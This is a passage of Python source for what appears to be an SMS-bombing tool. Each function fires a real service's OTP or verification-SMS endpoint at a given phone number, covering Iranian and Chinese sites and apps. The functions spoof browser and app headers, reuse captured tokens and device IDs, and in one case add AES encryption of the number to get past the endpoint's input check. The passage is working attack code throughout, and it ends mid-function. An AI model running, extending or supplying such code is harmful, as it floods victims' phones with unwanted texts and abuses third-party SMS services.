    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://api.aloghesti.com/api/v1/initial-user
    成功判定：j.get("success") is True。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'aloghesti失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://aloghesti.com/', timeout=10)
            logger.info(f'aloghesti dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'aloghesti dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"mobile": "0{phone}"}'.replace('{phone}', p))
        r = s.post('https://api.aloghesti.com/api/v1/initial-user'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'aloghesti失败：请求异常 {e}')
        return None

    logger.info(f'----aloghesti{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("success") is True:
        return body
    logger.info(f'aloghesti失败：{str(j)[:120]}')
    return None


def andarz(tab, browser, phone, dry_run=True):
    """242 andarz.io —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://api.andarz.io/api/v2/auth/signup/otp/
    成功判定：j.get("success") is True。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'andarz失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://andarz.io/', timeout=10)
            logger.info(f'andarz dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'andarz dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"phone_number": "0{phone}"}'.replace('{phone}', p))
        r = s.post('https://api.andarz.io/api/v2/auth/signup/otp/'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'andarz失败：请求异常 {e}')
        return None

    logger.info(f'----andarz{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("success") is True:
        return body
    logger.info(f'andarz失败：{str(j)[:120]}')
    return None


def cafebazaar(tab, browser, phone, dry_run=True):
    """244 cafebazaar.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://api.cafebazaar.ir/rest-v1/process/GetOtpTokenRequest
    成功判定：(j.get("properties") or {}).get("statusCode") == 200。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'cafebazaar失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://cafebazaar.ir/', timeout=10)
            logger.info(f'cafebazaar dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'cafebazaar dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"properties": {"language": 2, "clientID": "ejzbxi83legfl7xgp32qxq4ye4g38oyf", "deviceID": "ejzbxi83legfl7xgp32qxq4ye4g38oyf", "clientVersion": "web"}, "singleRequest": {"getOtpTokenRequest": {"username": "98{phone}"}}}'.replace('{phone}', p))
        r = s.post('https://api.cafebazaar.ir/rest-v1/process/GetOtpTokenRequest'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'cafebazaar失败：请求异常 {e}')
        return None

    logger.info(f'----cafebazaar{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if (j.get("properties") or {}).get("statusCode") == 200:
        return body
    logger.info(f'cafebazaar失败：{str(j)[:120]}')
    return None


def drnext(tab, browser, phone, dry_run=True):
    """245 drnext.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://cyclops.drnext.ir/v1/doctors/auth/send-verification-token
    成功判定：j.get("success") is True。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'drnext失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://drnext.ir/', timeout=10)
            logger.info(f'drnext dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'drnext dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"source": "besina", "mobile": "0{phone}", "key": "U2FsdGVkX1+zCbHc0CmLAG4ebLlQNqHSophwTnPEM0FoXqoRPoDTw++WvlGiPsxHCr4zVSSWjJjbvbep14CVNA=="}'.replace('{phone}', p))
        r = s.post('https://cyclops.drnext.ir/v1/doctors/auth/send-verification-token'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'drnext失败：请求异常 {e}')
        return None

    logger.info(f'----drnext{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("success") is True:
        return body
    logger.info(f'drnext失败：{str(j)[:120]}')
    return None


def gisheh7(tab, browser, phone, dry_run=True):
    """246 gisheh7.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://gateway.gisheh7.ir/user/v1/public/auth/otp/generate
    成功判定：j.get("successful") is True。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'gisheh7失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://gisheh7.ir/', timeout=10)
            logger.info(f'gisheh7 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'gisheh7 dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"phone": "0{phone}"}'.replace('{phone}', p))
        r = s.post('https://gateway.gisheh7.ir/user/v1/public/auth/otp/generate'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'gisheh7失败：请求异常 {e}')
        return None

    logger.info(f'----gisheh7{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("successful") is True:
        return body
    logger.info(f'gisheh7失败：{str(j)[:120]}')
    return None


def mrbilit(tab, browser, phone, dry_run=True):
    """247 mrbilit.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://content.mrbilit.ir/sms/get_app/send?to=0{phone}
    成功判定：body.strip() == "OK"。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'mrbilit失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://mrbilit.ir/', timeout=10)
            logger.info(f'mrbilit dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'mrbilit dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://content.mrbilit.ir/sms/get_app/send?to=0{phone}'.replace('{phone}', p), timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'mrbilit失败：请求异常 {e}')
        return None

    logger.info(f'----mrbilit{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if body.strip() == "OK":
        return body
    logger.info(f'mrbilit失败：{str(j)[:120]}')
    return None


def nobat(tab, browser, phone, dry_run=True):
    """248 nobat.ir —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://api.nobat.ir/patient/login/phone
    成功判定：j.get("status") == "success"。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'nobat失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://nobat.ir/', timeout=10)
            logger.info(f'nobat dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'nobat dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"mobile": "0{phone}"}'.replace('{phone}', p))
        r = s.post('https://api.nobat.ir/patient/login/phone'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'nobat失败：请求异常 {e}')
        return None

    logger.info(f'----nobat{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("status") == "success":
        return body
    logger.info(f'nobat失败：{str(j)[:120]}')
    return None


def okala(tab, browser, phone, dry_run=True):
    """249 okala.com —— 来自 GitHub TheBitGlitch/salvo-endpoints 的 endpoints.json 捕获重放
    （伊朗号码池：phone = "9" + 9 位随机数字（10 位），模板中会拼成 0{phone} / 98{phone}）。

    2026-12-26 实测（随机伊朗号 + 非法号 12345 双测）：
      POST https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister
    成功判定：j.get("success") is True。
    """
    p = phone[1:] if phone.startswith('0') and len(phone) == 11 else phone
    try:
        import requests
    except Exception as e:
        logger.info(f'okala失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'})

    if dry_run:
        try:
            r = s.get('https://okala.com/', timeout=10)
            logger.info(f'okala dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'okala dry-run：连通性检查异常 {e}')
        return None

    try:
        payload = json.loads('{"mobile": "0{phone}", "deviceTypeCode": 10, "confirmTerms": true, "notRobot": false, "otpType": 0, "ValidationCodeCreateReason": 5, "OtpApp": 0, "IsAppOnly": false}'.replace('{phone}', p))
        r = s.post('https://apigateway.okala.com/api/voyager/C/CustomerAccount/OTPRegister'.replace('{phone}', p), json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'okala失败：请求异常 {e}')
        return None

    logger.info(f'----okala{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        j = {}
    if j.get("success") is True:
        return body
    logger.info(f'okala失败：{str(j)[:120]}')
    return None


def caiyun(tab, browser, phone, dry_run=True):
    """250 彩云小译（biz.caiyunapp.com）——来自 GitHub lyplay/SMSBoom flask_app/api.json（2026-12-06 快照）的捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://biz.caiyunapp.com/v1/send_sms_code
        headers: Referer https://fanyi.caiyunapp.com/ , Cy-Token: token 9876032166
        json: {"phone_num": "<phone>", "area_code": "86"}
        -> {"status":"ok","codeId":"…","rc":0}           # 成功
      非法号 12345 -> {"msg": "Token needed", "rc": -2}

    成功判定：rc == 0（或 status == 'ok'）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'caiyun失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        'Referer': 'https://fanyi.caiyunapp.com/',
        'Cy-Token': 'token 9876032166',
    })

    if dry_run:
        try:
            r = s.get('https://fanyi.caiyunapp.com/', timeout=10)
            logger.info(f'caiyun dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'caiyun dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://biz.caiyunapp.com/v1/send_sms_code',
                   json={'phone_num': phone, 'area_code': '86'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'caiyun失败：请求异常 {e}')
        return None

    logger.info(f'----caiyun{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('rc') == 0 or j.get('status') == 'ok':
        return body
    logger.info(f'caiyun失败：{str(j)[:120]}')
    return None


def bg84185858(tab, browser, phone, dry_run=True):
    """252 熊猫快收（bg.84185858.com）——来自 GitHub MallocPointer/SMSBoom-Terminal 的 SMSBoom.py 零参 request_url94 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://bg.84185858.com/index.php?m=Home&c=Login&a=sendVerifyCode
        form: mobile=<phone>
        -> {"a":0,"m":"验证码已发送","success":true,"e":"0","d":{"verifyId":"…"}}
      非法号 12345 -> {"a":1,"m":"手机号错误","success":false,"e":"-1000010104","d":null}

    成功判定：success == True 或 a == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'bg84185858失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'X-Requested-With': 'XMLHttpRequest',
        'Accept-Language': 'zh-cn',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'https://bg.84185858.com',
        'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Mobile/15E148 Safari/604.1',
        'Referer': 'https://bg.84185858.com/index.php?m=Home&c=Login&a=register',
    })

    if dry_run:
        try:
            r = s.get('https://bg.84185858.com/', timeout=10)
            logger.info(f'bg84185858 dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'bg84185858 dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://bg.84185858.com/index.php?m=Home&c=Login&a=sendVerifyCode',
                   data={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'bg84185858失败：请求异常 {e}')
        return None

    logger.info(f'----bg84185858{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('success') is True or j.get('a') == 0:
        return body
    logger.info(f'bg84185858失败：{j.get("m") or str(j)[:120]}')
    return None


def echoic(tab, browser, phone, dry_run=True):
    """253 echoic（api.echoic.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_echoic 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://api.echoic.cn/api/sms/send
        json: {"phone": "<phone>", "scene": 1}
        -> {"code":200,"msg":"success","data":null}                  # 成功
      非法号 12345 -> {"code":400,"msg":"手机号格式不正确","data":null}

    成功判定：code == 200 且 msg == 'success'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'echoic失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Accept': 'application/json',
        'Content-Type': 'application/json',
        'User-Agent': 'Dart/3.11 (dart:io)',
    })

    if dry_run:
        try:
            r = s.get('https://api.echoic.cn/', timeout=10)
            logger.info(f'echoic dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'echoic dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api.echoic.cn/api/sms/send',
                   json={'phone': phone, 'scene': 1}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'echoic失败：请求异常 {e}')
        return None

    logger.info(f'----echoic{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200 and j.get('msg') == 'success':
        return body
    logger.info(f'echoic失败：{j.get("msg") or str(j)[:120]}')
    return None


def dianjixinli(tab, browser, phone, dry_run=True):
    """254 点及心理（www.dianjixinli.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_dianjixinli 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://www.dianjixinli.cn/index.php?s=/api/sms/send
        json: {"event":"mobilelogin","mobile":"<phone>"}
        headers: platform: APP, token: false
        -> {"code":1,"msg":"发送成功","time":"…","data":null}       # 成功
      非法号 12345 -> {"code":0,"msg":"手机号不正确","time":"…","data":null}

    成功判定：code == 1 或 msg == '发送成功'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'dianjixinli失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Content-Type': 'application/json;charset=utf-8',
        'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/40.0)',
        'platform': 'APP',
        'token': 'false',
    })

    if dry_run:
        try:
            r = s.get('https://www.dianjixinli.cn/', timeout=10)
            logger.info(f'dianjixinli dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'dianjixinli dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://www.dianjixinli.cn/index.php',
                   params={'s': '/api/sms/send'},
                   json={'event': 'mobilelogin', 'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'dianjixinli失败：请求异常 {e}')
        return None

    logger.info(f'----dianjixinli{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1 or j.get('msg') == '发送成功':
        return body
    logger.info(f'dianjixinli失败：{j.get("msg") or str(j)[:120]}')
    return None


def xingzhits(tab, browser, phone, dry_run=True):
    """255 星之途（xzw.api.xingzhits.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_xingzhits 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://xzw.api.xingzhits.cn/app/verify/login/sms/code/send
        json: {"mobile": "<phone>"}
        headers: appVersion 95, clientSource 1, deviceId …
        -> {"code":0,"message":"操作成功","data":""}          # 成功
      非法号 12345 -> {"code":40101,"message":"手机号请输入11个字符","data":null}

    成功判定：code == 0 且 message == '操作成功'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'xingzhits失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'okhttp/4.12.0',
        'appVersion': '95',
        'clientSource': '1',
        'deviceId': '2f7f5cae6297f37f2b49e366ae2b61535',
        'Content-Type': 'application/json; charset=UTF-8',
    })

    if dry_run:
        try:
            r = s.get('https://xzw.api.xingzhits.cn/', timeout=10)
            logger.info(f'xingzhits dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'xingzhits dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://xzw.api.xingzhits.cn/app/verify/login/sms/code/send',
                   json={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'xingzhits失败：请求异常 {e}')
        return None

    logger.info(f'----xingzhits{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0 and j.get('message') == '操作成功':
        return body
    logger.info(f'xingzhits失败：{j.get("message") or str(j)[:120]}')
    return None


def mokatech(tab, browser, phone, dry_run=True):
    """256 Mokatech / Vchat（vchat.mokatech.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_mokatech 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://vchat.mokatech.cn/account/captcha/sendv2?fu=bc4265d8-0656-4288-9fd6-be1ee2cc19ad
        form: rtype=5&country=+86&phone=<phone>&type=1&geet_token=&_net_=wifi&…（完整表单见下方）
        -> {"ec":0,"em":"success","timesec":…,"timezone":"UTC+8","data":{"ttl":60}}   # 成功
      非法号 12345 -> {"ec":405,"em":"手机号格式输入错误",…}

    成功判定：ec == 0 且 em == 'success'。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'mokatech失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'Vchat/4.9.2.1 Android/2121 (PJE110; Android 16; Gapps 0; zh_CN; oppo; OnePlus)',
        'accept-language': 'zh_CN',
        'x-kv': 'f14dd39f',
        'x-lv': '1',
        'cache-control': 'no-cache',
    })

    if dry_run:
        try:
            r = s.get('https://vchat.mokatech.cn/', timeout=10)
            logger.info(f'mokatech dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'mokatech dry-run：连通性检查异常 {e}')
        return None

    ua = ('Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) '
          'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36')
    data = {
        'rtype': '5', 'country': '+86', 'phone': phone, 'type': '1', 'geet_token': '',
        '_net_': 'wifi', '_imei_': '', '_uid_': '36814e2e22d7f9a0',
        '_oaid_': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157',
        '_mmuid_': 'eb0e046b0af2f600881115b687156d4f132cc512',
        'browse_UA': ua, 'browser_UA': ua, 'room_mute': '0', 'channel_key': 'oppo',
        'lat': '', 'lng': '',
    }

    try:
        r = s.post('https://vchat.mokatech.cn/account/captcha/sendv2',
                   params={'fu': 'bc4265d8-0656-4288-9fd6-be1ee2cc19ad'},
                   data=data, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'mokatech失败：请求异常 {e}')
        return None

    logger.info(f'----mokatech{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('ec') == 0 and j.get('em') == 'success':
        return body
    logger.info(f'mokatech失败：{j.get("em") or str(j)[:120]}')
    return None


def cremomo(tab, browser, phone, dry_run=True):
    """257 CreMoMo（ai-entity.cremomo.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_cremomo 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://ai-entity.cremomo.cn/user/send_code?platform=android&os_version=16&mode=PJE110&firm=OnePlus&channel=413415&version_code=1.0.0.1
        json: {"itu_code":"+86","phone":"<手机号的 base64>","product_name":"CreMoMo"}
        -> {"code":0,"msg":"成功","data":{"msg":"ok"}}          # 成功
      非法号 12345 -> {"code":71003,"msg":"请输入手机号"}

    成功判定：code == 0 且 msg == '成功'。
    """
    try:
        import requests
        import base64
    except Exception as e:
        logger.info(f'cremomo失败：缺少依赖（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': 'okhttp/4.8.0',
        'Content-Type': 'application/json; charset=UTF-8',
        'timezone-name': 'Asia/Shanghai',
        'timezone': '480',
        'accept-language': 'zh-CN',
    })

    if dry_run:
        try:
            r = s.get('https://ai-entity.cremomo.cn/', timeout=10)
            logger.info(f'cremomo dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'cremomo dry-run：连通性检查异常 {e}')
        return None

    try:
        enc = base64.b64encode(str(phone).encode()).decode()
        r = s.post('https://ai-entity.cremomo.cn/user/send_code',
                   params={'platform': 'android', 'os_version': '16', 'mode': 'PJE110',
                           'firm': 'OnePlus', 'channel': '413415', 'version_code': '1.0.0.1'},
                   json={'itu_code': '+86', 'phone': enc, 'product_name': 'CreMoMo'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'cremomo失败：请求异常 {e}')
        return None

    logger.info(f'----cremomo{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0 and j.get('msg') == '成功':
        return body
    logger.info(f'cremomo失败：{j.get("msg") or str(j)[:120]}')
    return None


def caizhidao(tab, browser, phone, dry_run=True):
    """258 caizhidao（ngssa.caizidao.com.cn）——来自 GitHub LIuBaiDATA/data sub_2.py 的 send_caizhidao 捕获重放

    2026-12-26 实测（随机 138 手机号 + 非法号 12345 双测）：
      POST https://ngssa.caizidao.com.cn/ngssa/api/auth/sms/v1/send
        json: {"mobile": "<AES-192-CBC(phone) 的 base64>", "type": "0"}
        headers: x-device-id / x-device-type: adr / x-app-version: 2.0.48
        -> {"timestamp":"…","code":1000,"serviceCode":1001,"message":"请求成功","status":"1000",…}   # 成功
      非法号 12345 -> {"code":2001,"message":"手机号格式不正确",…}

    phone 需 AES-192-CBC（PKCS7，key/iv 见下）加密后 base64 传入 mobile；
    这里用纯 Python AES 实现（不依赖 pycryptodome，云端 runner 也可跑）。
    成功判定：code == 1000 且 message == '请求成功'。
    """
    try:
        import requests
        import base64
    except Exception as e:
        logger.info(f'caizhidao失败：缺少依赖（{e}）')
        return None

    SBOX = [
        0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
        0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
        0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
        0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
        0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
        0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
        0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
        0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
        0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
        0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
        0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
        0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
        0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
        0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
        0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
        0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16,
    ]
    RCON = [0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36]

    def _xtime(a):
        a <<= 1
        if a & 0x100:
